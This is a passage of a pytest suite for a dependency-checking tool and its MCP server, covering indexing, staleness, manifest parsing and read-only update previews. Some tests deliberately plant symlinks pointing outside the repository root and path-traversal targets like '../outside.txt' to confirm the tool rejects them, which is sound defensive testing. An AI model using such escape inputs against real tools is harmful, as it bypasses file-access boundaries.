    result = RepositoryScanner().scan(
        tmp_path, RepositoryScanOptions(security=False, compatibility=False)
    )
    assert not result.capability("dependency_hygiene").complete
    assert result.metadata["coverage"]["uncovered"][0]["path"] == "composer.json"
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    context = service.repository_context()
    assert context["scope"]["repository_complete"]
    assert not context["complete"]
    assert context["coverage"]["uncovered"]
    assert "coverage.unsupported-manifest" in context["incomplete_reasons"]
    manifest.write_text('{"require":{"vendor/package":"2.0.0"}}')
    assert service.repository_context()["stale"]
    service.index_repository()
    manifest.unlink()
    assert service.repository_context()["stale"]


@pytest.mark.parametrize("filtered", [False, True])
def test_command_evidence_survives_queries_and_workflow_changes(tmp_path, filtered):
    (tmp_path / "requirements.txt").write_text("ruff==0.14.0\n")
    (tmp_path / "app.py").write_text("\n")
    service = DependencyAgentService(tmp_path)
    selection = {"ecosystems": ["PyPI"]} if filtered else {}
    service.index_repository(**selection)
    workflows = tmp_path / ".github" / "workflows"
    workflows.mkdir(parents=True)
    workflow = workflows / "quality.yml"
    workflow.write_text(
        "jobs:\n  quality:\n    steps:\n      - run: python -m ruff check .\n"
    )
    assert service.repository_context()["stale"]
    service.index_repository(**selection)
    result = service.explain_dependency("ruff")
    assert result["imports"] == []
    assert result["usages"][0]["kind"] == "command"
    assert result["usages"][0]["mapping_confidence"] == "exact"
    assert result["usages"][0]["location"]["path"] == ".github/workflows/quality.yml"
    assert service.dependency_impact("ruff")["usage_count"] == 1
    assert not service.repository_context()["stale"]
    workflow.write_text(
        "jobs:\n  quality:\n    steps:\n      - run: unknown-quality-tool\n"
    )
    assert service.repository_context()["stale"]
    service.index_repository(**selection)
    assert not service.explain_dependency("ruff")["usage_complete"]
    workflow.unlink()
    assert service.repository_context()["stale"]


def test_conflicting_npm_locks_preserve_unknown_resolution_until_refresh(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies":{"tool":"^1.0.0"}}')
    (tmp_path / "app.js").write_text('import "tool";\n')
    (tmp_path / "package-lock.json").write_text(
        '{"packages":{"node_modules/tool":{"version":"1.0.0"}}}'
    )
    yarn = tmp_path / "yarn.lock"
    yarn.write_text("# yarn lock\n")
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    context = service.repository_context()
    assert not context["complete"]
    assert "resolution.package-manager-ambiguous" in context["incomplete_reasons"]
    assert service.explain_dependency("tool")["resolved_versions"] == []
    command = [
        "scan",
        str(tmp_path),
        "--offline",
        "--fail-on",
        "hygiene-incomplete",
        "--format",
        "json",
    ]
    assert main(command) == 1
    yarn.unlink()
    assert service.repository_context()["stale"]
    service.index_repository()
    assert service.explain_dependency("tool")["resolved_versions"] == ["1.0.0"]
    assert main(command) == 0


def test_rejected_workflow_symlink_is_hashed_without_reading_outside(tmp_path):
    root = tmp_path / "repo"
    root.mkdir()
    (root / "requirements.txt").write_text("ruff==0.14.0\n")
    workflows = root / ".github" / "workflows"
    workflows.mkdir(parents=True)
    outside = tmp_path / "private.yml"
    outside.write_text("jobs: SECRET OUTSIDE DATA")
    workflow = workflows / "quality.yml"
    try:
        workflow.symlink_to(outside)
    except OSError:
        pytest.skip("symlinks unavailable")
    service = DependencyAgentService(root)
    service.index_repository()
    context = service.repository_context()
    assert not context["stale"]
    assert not context["complete"]
    assert context["coverage"]["uncovered"]
    assert "SECRET OUTSIDE DATA" not in json.dumps(context)
    workflow.unlink()
    assert service.repository_context()["stale"]


def test_workflow_directory_symlink_never_hashes_descendant_data(tmp_path, monkeypatch):
    from depcheck.indexing import fingerprints

    root = tmp_path / "repo"
    root.mkdir()
    (root / "requirements.txt").write_text("ruff==0.14.0\n")
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "workflows").write_text("private outside file")
    try:
        (root / ".github").symlink_to(outside, target_is_directory=True)
    except OSError:
        pytest.skip("symlinks unavailable")
    original = fingerprints._file_digest

    def bounded_digest(path):
        assert path.resolve().is_relative_to(root), "hashed outside audit root"
        return original(path)

    monkeypatch.setattr(fingerprints, "_file_digest", bounded_digest)
    service = DependencyAgentService(root)
    service.index_repository()
    assert not service.repository_context()["complete"]
    assert not service.repository_context()["stale"]


@pytest.mark.parametrize("filtered", [False, True])
def test_cargo_legacy_index_retains_edition_scope_and_read_only_refresh(
    tmp_path, filtered
):
    manifest = tmp_path / "Cargo.toml"
    text = (
        '[package]\nname="app"\nversion="0.1.0"\nedition="2021"\n'
        '[dev_dependencies]\nfoo="1"\n'
    )
    manifest.write_text(text)
    service = DependencyAgentService(tmp_path)
    selection = {"ecosystems": ["Cargo"]} if filtered else {}
    service.index_repository(**selection)
    cache = tmp_path / ".depcheck/index.sqlite3"
    before = (cache.read_bytes(), cache.stat().st_mtime_ns)
    result = service.explain_dependency(
        "foo", ecosystem="Cargo", project_id="cargo:cargo:."
    )
    declaration = result["declarations"][0]
    assert declaration["scope"] == "development" and declaration["kind"] == "direct"
    assert declaration["location"]["line"] == 6
    assert declaration["metadata"]["legacy_section"]["status"] == "accepted"
    assert result["resolved_versions"] == [] and not result["usage_complete"]
    assert before == (cache.read_bytes(), cache.stat().st_mtime_ns)
    stat = manifest.stat()
    manifest.write_text(text.replace('edition="2021"', 'edition="2024"'))
    import os

    os.utime(manifest, ns=(stat.st_atime_ns, stat.st_mtime_ns))
    assert service.repository_context()["stale"]
    with pytest.raises(RuntimeError, match="stale"):
        service.explain_dependency("foo", ecosystem="Cargo")
    assert before == (cache.read_bytes(), cache.stat().st_mtime_ns)
    service.index_repository(**selection)
    result = service.explain_dependency("foo", ecosystem="Cargo")
    assert result["declarations"][0]["kind"] == "configuration"
    assert (
        result["declarations"][0]["metadata"]["legacy_section"]["status"] == "rejected"
    )
    assert not result["evidence_complete"]


@pytest.mark.parametrize("filtered", [False, True])
def test_cargo_inventory_queries_and_lock_freshness(tmp_path, filtered):
    (tmp_path / "Cargo.toml").write_text(
        '[package]\nname="demo"\nversion="0.1.0"\n[dependencies]\nfoo="1"\n'
    )
    lock = tmp_path / "Cargo.lock"
    lock_text = (
        'version = 4\n[[package]]\nname="foo"\nversion="1.2.3"\n'
        'source="registry+https://github.com/rust-lang/crates.io-index"\n'
    )
    lock.write_text(lock_text)
    source = tmp_path / "lib.rs"
    source.write_text("use foo::Thing;\n")
    service = DependencyAgentService(tmp_path)
    selection = {"ecosystems": ["Cargo"]} if filtered else {}
    service.index_repository(**selection)
    result = service.explain_dependency(
        "foo", ecosystem="Cargo", project_id="cargo:cargo:."
    )
    assert result["resolved_versions"] == ["1.2.3"]
    assert result["usages"][0]["reference"] == "foo"
    assert result["usages"][0]["mapping_confidence"] == "inferred"
    assert result["usages"][0]["scope"] == "unknown"
    assert result["usages"][0]["location"]["line"] == 1
    assert not result["usage_complete"]
    assert not result["evidence_complete"]
    assert service.dependency_impact("foo", ecosystem="Cargo")["usage_count"] == 1
    assert not service.repository_context()["stale"]
    from depcheck.filesystem import default_index_path

    cache = default_index_path(tmp_path)
    cache_before = (cache.read_bytes(), cache.stat().st_mtime_ns)
    source.write_text("// source changed\nuse foo::Other;\n")
    assert service.repository_context()["stale"]
    with pytest.raises(RuntimeError, match="stale"):
        service.explain_dependency("foo", ecosystem="Cargo")
    assert (cache.read_bytes(), cache.stat().st_mtime_ns) == cache_before
    lock.write_text(lock_text.replace("1.2.3", "1.2.4"))
    assert service.repository_context()["stale"]
    service.index_repository(**selection)
    assert service.explain_dependency("foo", ecosystem="Cargo")[
        "resolved_versions"
    ] == ["1.2.4"]
    assert (
        service.explain_dependency("foo", ecosystem="Cargo")["usages"][0]["location"][
            "line"
        ]
        == 2
    )


@pytest.mark.parametrize("ecosystem", ["PyPI", "npm", "Maven"])
def test_manifest_positions_survive_cached_explain_and_refresh(tmp_path, ecosystem):
    if ecosystem == "PyPI":
        manifest = tmp_path / "pyproject.toml"
        text = '[project]\ndependencies = [\n    "requests==2.31.0",\n]\n'
        package, project_id, line, column = "requests", "pypi:python:.", 3, 5
    elif ecosystem == "npm":
        manifest = tmp_path / "package.json"
        text = '{\n  "dependencies": {\n    "requests": "1.0.0"\n  }\n}\n'
        package, project_id, line, column = "requests", "npm:npm:.", 3, 5
    else:
        manifest = tmp_path / "pom.xml"
        text = "<project>\n  <dependencies>\n    <dependency><groupId>example</groupId><artifactId>requests</artifactId><version>1.0.0</version></dependency>\n  </dependencies>\n</project>\n"
        package, project_id, line, column = "example:requests", "maven:maven:.", 3, 5
    manifest.write_text(text)
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    for _ in range(2):
        service.index_repository()
        explanation = service.explain_dependency(
            package, ecosystem=ecosystem, project_id=project_id
        )
        assert explanation["declarations"][0]["location"] == {
            "path": manifest.name,
            "line": line,
            "column": column,
        }
    manifest.write_text("\n" + text)
    assert service.repository_context()["stale"]
    service.index_repository()
    assert (
        service.explain_dependency(package, ecosystem=ecosystem, project_id=project_id)[
            "declarations"
        ][0]["location"]["line"]
        == line + 1
    )


def test_explanations_and_impacts_retain_incomplete_usage_coverage(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies":{"component-lib":"1.0.0"}}')
    (tmp_path / "App.astro").write_text("<div>{component}</div>\n")
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    query = service.query_dependencies("component-lib")
    assert query["dependencies"][0]["usage_complete"] is False
    explanation = service.explain_dependency("component-lib")
    assert explanation["usages"] == []
    assert explanation["usage_complete"] is False
    assert explanation["evidence_complete"] is False
    impact = service.dependency_impact("component-lib")
    assert impact["usage_count"] == 0
    assert impact["usage_complete"] is False
    assert impact["evidence_complete"] is False


def test_scan_cli_uses_the_canonical_schema(
    tmp_path: Path,
    capsys,
) -> None:
    make_python_project(tmp_path)

    exit_code = main(
        [
            "scan",
            str(tmp_path),
            "--no-security",
            "--format",
            "json",
        ]
    )

    payload = json.loads(capsys.readouterr().out)
    assert exit_code == 0
    assert payload["schema"] == "depcheck.scan.v1"
    assert payload["summary"]["status"] == "incomplete"
    assert payload["capabilities"]["security"]["state"] == "skipped"


def test_index_query_and_update_preview_share_one_service(
    tmp_path: Path,
    capsys,
) -> None:
    make_python_project(tmp_path)

    assert main(["index", str(tmp_path)]) == 0
    capsys.readouterr()
    assert (
        main(
            [
                "query",
                str(tmp_path),
                "requests",
                "--ecosystem",
                "PyPI",
                "--project",
                "pypi:python:.",
            ]
        )
        == 0
    )
    query = json.loads(capsys.readouterr().out)
    assert query["dependencies"][0]["package"] == "requests"

    preview = DependencyAgentService(tmp_path).plan_dependency_updates(
        {"requests": "==2.32.4"},
        ecosystem="PyPI",
        project_id="pypi:python:.",
    )
    assert preview["read_only"] is True
    assert "requests==2.32.4" in preview["plans"][0]["preview"]
    assert (tmp_path / "requirements.txt").read_text(encoding="utf-8") == (
        "requests==2.31.0\n"
    )


@pytest.mark.filterwarnings("ignore:Field 'lifespan' has an incomplete definition")
def test_mcp_server_exposes_the_dependency_capability_set(
    tmp_path: Path,
) -> None:
    make_python_project(tmp_path)
    scanned = DependencyAgentService(tmp_path).scan_repository()
    assert scanned["schema"] == "depcheck.scan.v1"
    assert scanned["capabilities"]["security"]["state"] == "skipped"
    assert scanned["context"]["stale"] is False
    assert scanned["truncated"] is False

    server = create_server(allowed_roots=(tmp_path,))
    tool_definitions = asyncio.run(server.list_tools())
    tool_names = {tool.name for tool in tool_definitions}
    for tool in tool_definitions:
        assert tool.annotations is not None
        assert tool.annotations.openWorldHint is (
            tool.name == "verify_registry_package"
        )
        assert tool.annotations.readOnlyHint is (
            tool.name not in {"index_repository", "scan_repository"}
        )

    assert tool_names == {
        "backend_info",
        "compare_dependency_snapshots",
        "dependency_impact",
        "explain_dependency",
        "index_repository",
        "inspect_dependency_sbom",
        "inspect_cmake_model",
        "plan_dependency_updates",
        "query_dependencies",
        "repository_context",
        "scan_repository",
        "inspect_evidence",
        "reevaluate_vulnerabilities",
        "analyze_python_calls",
        "export_evidence",
        "compare_inventories",
        "compare_package_behavior",
        "compare_package_names",
        "verify_registry_package",
    }


def test_cli_honors_configured_exit_policy_and_reports_evaluation(
    tmp_path: Path, capsys
) -> None:
    (tmp_path / ".depcheck.toml").write_text(
        'fail-on = ["missing"]\n[import-map]\nrequests = "requests"\n'
    )
    (tmp_path / "app.py").write_text("import requests\n")
    assert main(["scan", str(tmp_path), "--offline", "--format", "json"]) == 1
    payload = json.loads(capsys.readouterr().out)
    assert payload["metadata"]["policy"]["status"] == "fail"
    assert payload["metadata"]["policy"]["fail_on"] == ["missing"]


def test_offline_disables_all_network_stages(
    tmp_path: Path, monkeypatch, capsys
) -> None:
    def no_network(*args, **kwargs):
        pytest.fail("offline scan attempted a network request")

    monkeypatch.setattr("requests.Session.request", no_network)
    make_python_project(tmp_path)
    (tmp_path / ".depcheck.toml").write_text("compatibility = true\n")
    assert main(["scan", str(tmp_path), "--offline", "--compatibility"]) == 0
    capsys.readouterr()
    DependencyAgentService(tmp_path).scan_repository()


def test_explain_matches_exact_package_before_applying_result_limit(
    tmp_path: Path,
) -> None:
    (tmp_path / "requirements.txt").write_text(
        "a-requests==1\nb-requests==1\nrequests==2.31.0\n"
    )
    service = DependencyAgentService(tmp_path, max_results=1)
    service.index_repository()
    result = service.explain_dependency("requests")
    assert result["package"] == "requests"


def test_query_paginates_all_matches_after_filtering(tmp_path: Path) -> None:
    packages = [f"package-{index:03d}" for index in range(65)]
    (tmp_path / "requirements.txt").write_text(
        "\n".join(f"{package}==1.0" for package in packages)
    )
    service = DependencyAgentService(tmp_path, max_results=7)
    service.index_repository()
    collected = []
    offset = 0
    while True:
        page = service.query_dependencies(limit=20, offset=offset)
        assert page["offset"] == offset
        assert page["count"] <= 7
        collected.extend(item["package"] for item in page["dependencies"])
        if not page["truncated"]:
            assert page["next_offset"] is None
            break
        assert page["next_offset"] == offset + page["count"]
        offset = page["next_offset"]
    assert collected == packages
    filtered = service.query_dependencies(
        "package-05", ecosystem="PyPI", project_id="pypi:python:.", limit=3, offset=2
    )
    assert [item["package"] for item in filtered["dependencies"]] == packages[52:55]
    assert filtered["next_offset"] == 5
    assert service.query_dependencies(offset=100)["dependencies"] == []
    with pytest.raises(ValueError, match="offset"):
        service.query_dependencies(offset=-1)


def test_cli_query_exposes_pagination(tmp_path: Path, capsys) -> None:
    (tmp_path / "requirements.txt").write_text("alpha==1\nbeta==1\ngamma==1\n")
    assert main(["index", str(tmp_path)]) == 0
    capsys.readouterr()
    assert main(["query", str(tmp_path), "--limit", "1", "--offset", "1"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert [item["package"] for item in payload["dependencies"]] == ["beta"]
    assert payload["next_offset"] == 2
    assert main(["query", str(tmp_path), "--offset", "-1"]) == 2
    assert "offset" in capsys.readouterr().err


def test_unqualified_explain_preserves_non_python_package_names(tmp_path: Path) -> None:
    (tmp_path / "go.mod").write_text(
        "module example.com/app\nrequire example.com/Some_Module v1.2.3\n"
    )
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    assert service.explain_dependency("example.com/Some_Module")["package"] == (
        "example.com/Some_Module"
    )


def test_update_preview_respects_excluded_directories(tmp_path: Path) -> None:
    make_python_project(tmp_path)
    (tmp_path / "generated").mkdir()
    (tmp_path / "generated" / "requirements.txt").write_text("requests==2.30.0\n")
    (tmp_path / ".depcheck.toml").write_text('excluded-directories = ["generated"]\n')
    plans = DependencyAgentService(tmp_path).plan_dependency_updates(
        {"requests": "2.32.4"}
    )
    assert [plan["file"] for plan in plans["plans"]] == ["requirements.txt"]


@pytest.mark.parametrize(
    "hash_suffix", [" --hash=sha256:abc", " \\\n    --hash=sha256:abc"]
)
def test_update_preview_does_not_retain_hashes_for_another_version(
    tmp_path: Path, hash_suffix: str
) -> None:
    from depcheck.compatibility.safe_updater import RequirementsUpdater

    path = tmp_path / "requirements.txt"
    content = f"requests==2.31.0{hash_suffix}\n"
    path.write_text(content)
    with pytest.raises(ValueError, match="hash"):
        RequirementsUpdater(tmp_path).plan(path, {"requests": "2.32.4"})
    assert path.read_text() == content


def test_mcp_stdio_calls_all_tools_and_rejects_unapproved_root(tmp_path: Path) -> None:
    from mcp import ClientSession, StdioServerParameters
    from mcp.client.stdio import stdio_client

    make_python_project(tmp_path)

    async def exercise():
        server = StdioServerParameters(
            command=sys.executable,
            args=mcp_stdio_arguments("--allow-root", str(tmp_path)),
        )
        async with stdio_client(server) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                calls = [
                    ("index_repository", {}),
                    ("scan_repository", {}),
                    ("repository_context", {}),
                    ("query_dependencies", {"query": "requests"}),
                    ("explain_dependency", {"package": "requests"}),
                    ("dependency_impact", {"package": "requests"}),
                    ("plan_dependency_updates", {"updates": {"requests": "2.32.4"}}),
                ]
                for name, arguments in calls:
                    result = await session.call_tool(name, arguments)
                    assert not result.isError, (name, result)
                    payload = json.loads(result.content[0].text)
                    assert "error" not in payload, (name, payload)
                rejected = await session.call_tool(
                    "index_repository", {"project_root": str(tmp_path.parent)}
                )
                assert rejected.isError

    async def bounded_exercise():
        async with asyncio.timeout(20):
            await exercise()

    asyncio.run(bounded_exercise())
    assert (tmp_path / "requirements.txt").read_text() == "requests==2.31.0\n"


def test_client_roots_decode_file_uri_once(tmp_path: Path) -> None:
    from depcheck.agent.mcp_server import _client_root_policy

    root = tmp_path / "repo%2F with space"
    root.mkdir()

    async def list_roots():
        return SimpleNamespace(roots=[SimpleNamespace(uri=root.as_uri())])

    context = SimpleNamespace(
        request_context=SimpleNamespace(session=SimpleNamespace(list_roots=list_roots))
    )
    policy = asyncio.run(_client_root_policy(context))
    assert policy.allowed_roots == (root.resolve(),)


def test_client_roots_use_native_windows_uri_conversion(tmp_path: Path, monkeypatch):
    import nturl2path

    uri = "file:///C:/workspace/repo%252Fwith%20space"
    converted = []

    def native_conversion(path):
        decoded = nturl2path.url2pathname(path)
        converted.append(decoded)
        assert decoded == r"C:\workspace\repo%2Fwith space"
        return str(tmp_path)

    monkeypatch.setattr(mcp_server, "url2pathname", native_conversion, raising=False)

    async def list_roots():
        return SimpleNamespace(roots=[SimpleNamespace(uri=uri)])

    context = SimpleNamespace(
        request_context=SimpleNamespace(session=SimpleNamespace(list_roots=list_roots))
    )
    policy = asyncio.run(mcp_server._client_root_policy(context))
    assert policy.allowed_roots == (tmp_path.resolve(),)
    assert len(converted) == 1


def test_mcp_stdio_uses_client_roots_without_fixed_allowlist(tmp_path: Path) -> None:
    from mcp import ClientSession, StdioServerParameters
    from mcp.client.stdio import stdio_client
    from mcp.types import ListRootsResult, Root

    root = tmp_path / "client repo%2F"
    root.mkdir()
    make_python_project(root)

    async def exercise():
        async def list_roots(context):
            return ListRootsResult(roots=[Root(uri=root.as_uri(), name="Repository")])

        server = StdioServerParameters(
            command=sys.executable,
            args=mcp_stdio_arguments(),
            env={"DEPCHECK_ALLOWED_ROOTS": ""},
        )
        async with stdio_client(server) as (read, write):
            async with ClientSession(
                read, write, list_roots_callback=list_roots
            ) as session:
                await session.initialize()
                result = await session.call_tool("index_repository", {})
                assert not result.isError, result
                result = await session.call_tool(
                    "query_dependencies", {"query": "requests"}
                )
                assert not result.isError, result
                payload = json.loads(result.content[0].text)
                assert payload["dependencies"][0]["resolved_version"] == "2.31.0"
                rejected = await session.call_tool(
                    "index_repository", {"project_root": str(tmp_path)}
                )
                assert rejected.isError

    async def bounded():
        async with asyncio.timeout(20):
            await exercise()

    asyncio.run(bounded())
    assert (root / "requirements.txt").read_text() == "requests==2.31.0\n"


def test_context_runtime_capabilities_match_registered_packs(tmp_path: Path) -> None:
    from depcheck.ecosystems import create_default_registry
    from depcheck.indexing import RepositoryIndex

    registry = create_default_registry()
    missing = RepositoryIndex(tmp_path).context()
    assert missing["runtime_capabilities"] == registry.runtime_capabilities()
    make_python_project(tmp_path)
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    context = service.repository_context()
    for project in context["projects"]:
        assert (
            set(project["supported_capabilities"])
            == registry.get(project["ecosystem"]).capabilities
        )
    assert "update_preview" in context["runtime_capabilities"]["PyPI"]
    assert "update_preview" not in context["runtime_capabilities"]["npm"]


@pytest.mark.parametrize(
    "manifest,content",
    [
        (
            "pyproject.toml",
            '[project]\nname="demo"\nversion="1"\ndependencies=["requests==2.31.0"]\n',
        ),
        ("package.json", '{"dependencies":{"requests":"1.0"}}'),
        ("requirements.txt", "requests @ https://example.org/requests.whl\n"),
    ],
)
def test_unsupported_update_target_has_diagnostic(
    tmp_path: Path, manifest: str, content: str
) -> None:
    (tmp_path / manifest).write_text(content)
    result = DependencyAgentService(tmp_path).plan_dependency_updates(
        {"requests": "2.32.4"}
    )
    assert result["plans"] == []
    assert any(d["code"] == "update.unsupported-target" for d in result["diagnostics"])
    assert (tmp_path / manifest).read_text() == content


def test_update_noop_and_partial_support_are_distinguished(tmp_path: Path) -> None:
    make_python_project(tmp_path)
    service = DependencyAgentService(tmp_path)
    noop = service.plan_dependency_updates({"requests": "2.31.0"})
    assert noop["plans"] == []
    assert noop["diagnostics"] == []
    partial = service.plan_dependency_updates({"requests": "2.32.4", "unknown": "1.0"})
    assert len(partial["plans"]) == 1
    assert len(partial["diagnostics"]) == 1
    assert "unknown" in partial["diagnostics"][0]["message"]


def test_precommit_scan_is_offline_with_compatibility_enabled(
    tmp_path: Path, monkeypatch, capsys
) -> None:
    import shlex

    import requests

    make_python_project(tmp_path)
    (tmp_path / ".depcheck.toml").write_text("security=true\ncompatibility=true\n")

    def reject_network(*args, **kwargs):
        pytest.fail("offline hook attempted network access")

    monkeypatch.setattr(requests.Session, "request", reject_network)
    hook = json.loads(
        (Path(__file__).resolve().parents[1] / ".pre-commit-hooks.yaml").read_text()
    )[0]
    command = shlex.split(hook["entry"])
    assert "--offline" in command
    assert main([*command[1:], str(tmp_path)]) == 0
    output = capsys.readouterr().out
    assert output
    (tmp_path / "app.py").write_text("import (\n")
    assert main([*command[1:], str(tmp_path)]) == 1


def test_explicit_unsupported_ecosystem_reports_diagnostic(tmp_path: Path) -> None:
    result = DependencyAgentService(tmp_path).plan_dependency_updates(
        {"left-pad": "1.3.0"}, ecosystem="npm"
    )
    assert result["error"]["code"] == "capability.unsupported"
    assert result["diagnostics"][0]["code"] == "capability.unsupported"


def test_add_missing_still_produces_a_supported_preview(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text("")
    result = DependencyAgentService(tmp_path).plan_dependency_updates(
        {"requests": "2.32.4"}, add_missing=True
    )
    assert result["diagnostics"] == []
    assert result["plans"][0]["added"] == {"requests": "==2.32.4"}


@pytest.mark.parametrize(
    "command",
    [
        ["update", "requests=2.32.4", "--ecosystem", "npm"],
        ["update", "missing=1.0"],
        ["explain", "missing"],
        ["impact", "missing"],
    ],
)
def test_cli_service_errors_return_failure(
    tmp_path: Path, capsys, command: list[str]
) -> None:
    make_python_project(tmp_path)
    DependencyAgentService(tmp_path).index_repository()
    assert main([command[0], str(tmp_path), *command[1:]]) == 2
    payload = json.loads(capsys.readouterr().out)
    assert "error" in payload or payload["diagnostics"]


def test_stale_index_queries_require_refresh(tmp_path: Path) -> None:
    make_python_project(tmp_path)
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    (tmp_path / "requirements.txt").write_text("requests==2.32.4\n")
    for query in (
        service.query_dependencies,
        service.explain_dependency,
        service.dependency_impact,
    ):
        with pytest.raises(RuntimeError, match="stale"):
            query("requests")
    service.index_repository()
    assert service.explain_dependency("requests")["resolved_version"] == "2.32.4"


def test_corrupt_index_is_a_cli_error_without_traceback(tmp_path: Path, capsys) -> None:
    (tmp_path / ".depcheck").mkdir()
    (tmp_path / ".depcheck" / "index.sqlite3").write_bytes(b"not a database")
    assert main(["context", str(tmp_path)]) == 2
    stderr = capsys.readouterr().err
    assert "database" in stderr
    assert "Traceback" not in stderr


def test_mcp_missing_extra_has_an_actionable_cli_error(monkeypatch, capsys) -> None:

    monkeypatch.setattr(mcp_server, "FastMCP", None)
    with pytest.raises(SystemExit) as exit_info:
        mcp_server.cli([])
    assert exit_info.value.code == 2
    error = capsys.readouterr().err
    assert "depcheck[agent]" in error
    assert "Traceback" not in error


def test_update_file_and_group_selection_share_service_semantics(tmp_path, capsys):
    make_python_project(tmp_path)
    manifest = tmp_path / "pyproject.toml"
    manifest.write_text(
        '[project]\ndependencies=["requests==2.30.0"]\n[project.optional-dependencies]\ntest=["requests==2.29.0"]\n'
    )
    original = {
        p.name: p.read_bytes() for p in [manifest, tmp_path / "requirements.txt"]
    }
    service = DependencyAgentService(tmp_path)
    result = service.plan_dependency_updates(
        {"requests": "2.32.4"}, target_file="pyproject.toml", group="optional:test"
    )
    assert result["plans"][0]["groups"] == ["optional:test"]
    assert "requests==2.30.0" in result["plans"][0]["preview"]
    assert "requests==2.32.4" in result["plans"][0]["preview"]
    assert (
        main(
            [
                "update",
                str(tmp_path),
                "requests=2.32.4",
                "--file",
                "pyproject.toml",
                "--group",
                "optional:test",
            ]
        )
        == 0
    )
    assert json.loads(capsys.readouterr().out) == result
    assert (
        service.plan_dependency_updates({"requests": "2.32.4"})["plans"][0]["file"]
        == "requirements.txt"
    )
    assert (
        service.plan_dependency_updates(
            {"requests": "2.32.4"}, target_file="requirements.txt"
        )["plans"][0]["file"]
        == "requirements.txt"
    )
    assert {
        p.name: p.read_bytes() for p in [manifest, tmp_path / "requirements.txt"]
    } == original


@pytest.mark.parametrize(
    "target",
    ["../outside.txt", "/tmp/outside.txt", "missing.txt", "excluded/requirements.txt"],
)
def test_explicit_update_target_respects_exclusions_and_root(tmp_path, target):
    make_python_project(tmp_path)
    (tmp_path / ".depcheck.toml").write_text('excluded-directories=["excluded"]\n')
    (tmp_path / "excluded").mkdir()
    (tmp_path / "excluded/requirements.txt").write_text("requests==1")
    with pytest.raises((ValueError, PermissionError)):
        DependencyAgentService(tmp_path).plan_dependency_updates(
            {"requests": "2"}, target_file=target
        )


def test_explicit_update_rejects_symlink_and_arbitrary_file(tmp_path):
    root = tmp_path / "root"
    root.mkdir()
    make_python_project(root)
    outside = tmp_path / "outside.txt"
    outside.write_text("requests==1")
    (root / "requirements-link.txt").symlink_to(outside)
    with pytest.raises(PermissionError):
        DependencyAgentService(root).plan_dependency_updates(
            {"requests": "2"}, target_file="requirements-link.txt"
        )
    (root / "notes.txt").write_text("requests==1")
    result = DependencyAgentService(root).plan_dependency_updates(
        {"requests": "2"}, target_file="notes.txt"
    )
    assert result["diagnostics"][0]["code"] == "update.unsupported-target"


@pytest.mark.parametrize(
    ("dependencies", "group", "version", "code"),
    [
        ('[project]\ndependencies=["requests==1"]', "project", "1", None),
        (
            '[project]\ndependencies=["requests @ https://example.org/r.whl"]',
            "project",
            "2",
            "update.unsupported-target",
        ),
        (
            '[project]\ndependencies=["requests==1"]\n[project.optional-dependencies]\ntest=["requests==1"]',
            None,
            "2",
            "update.ambiguous-target",
        ),
    ],
)
def test_pyproject_update_cli_distinguishes_noop_unsupported_and_ambiguous(
    tmp_path, capsys, dependencies, group, version, code
):
    (tmp_path / "pyproject.toml").write_text(dependencies)
    args = ["update", str(tmp_path), f"requests={version}", "--file", "pyproject.toml"]
    if group:
        args += ["--group", group]
    assert main(args) == (2 if code else 0)
    result = json.loads(capsys.readouterr().out)
    assert result["plans"] == []
    assert (
        ([d["code"] for d in result["diagnostics"]] == [code])
        if code
        else not result["diagnostics"]
    )
    assert (tmp_path / "pyproject.toml").read_text() == dependencies


def test_pyproject_update_parameters_in_mcp_schema(tmp_path):
    server = create_server()
    tool = next(
        t
        for t in asyncio.run(server.list_tools())
        if t.name == "plan_dependency_updates"
    )
    for name in ["target_file", "group"]:
        assert tool.inputSchema["properties"][name]["default"] is None
    assert tool.annotations.readOnlyHint is True
    assert tool.annotations.openWorldHint is False


def test_explicit_update_exclusion_cannot_be_bypassed_by_manifest_symlink(tmp_path):
    (tmp_path / ".depcheck.toml").write_text('excluded-directories=["vendor"]\n')
    (tmp_path / "vendor").mkdir()
    (tmp_path / "vendor/requirements.txt").write_text("requests==1\n")
    (tmp_path / "requirements.txt").symlink_to("vendor/requirements.txt")
    for target in ["vendor/requirements.txt", "requirements.txt"]:
        with pytest.raises(ValueError, match="excluded"):
            DependencyAgentService(tmp_path).plan_dependency_updates(
                {"requests": "2"}, target_file=target
            )


@pytest.mark.parametrize(
    ("token", "expected", "group"),
    [
        ("requests=2.32.4", "==2.32.4", None),
        ("requests==2.32.4", "==2.32.4", "project"),
        ("requests===2.32.4", "==2.32.4", None),
        ("requests====2.32.4", "===2.32.4", None),
    ],
)
def test_update_explicit_equality_specifiers_preserve_legacy_cli_semantics(
    tmp_path, capsys, token, expected, group
):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\ndependencies=["requests==1"]\n'
    )
    args = ["update", str(tmp_path), token, "--file", "pyproject.toml"]
    if group is not None:
        args.extend(["--group", group])
    assert main(args) == 0
    result = json.loads(capsys.readouterr().out)
    assert result["plans"][0]["updated"] == {"requests": expected}


def test_component_update_does_not_follow_alias_into_another_owner(tmp_path):
    for name in ("a", "b"):
        component = tmp_path / name
        component.mkdir()
        (component / "pyproject.toml").write_text(
            f'[project]\nname="{name}"\nversion="1.0"\ndependencies=[]\n'
        )
    target = tmp_path / "b/requirements.txt"
    target.write_text("PyYAML==6.0.2\n")
    (tmp_path / "a/requirements.txt").symlink_to(target)
    result = DependencyAgentService(tmp_path).plan_dependency_updates(
        {"pyyaml": "6.0.3"}, project_id="pypi:python:a"
    )
    assert not result["plans"] and result["diagnostics"]
    assert target.read_text() == "PyYAML==6.0.2\n"


def test_snapshot_comparison_counts_repeated_declarations(tmp_path):

    requirements = tmp_path / "requirements.txt"
    for name, count in (("before.json", 2), ("after.json", 1)):
        requirements.write_text("PyYAML==6.0.2\n" * count)
        result = RepositoryScanner().scan(
            tmp_path, RepositoryScanOptions(security=False)
        )
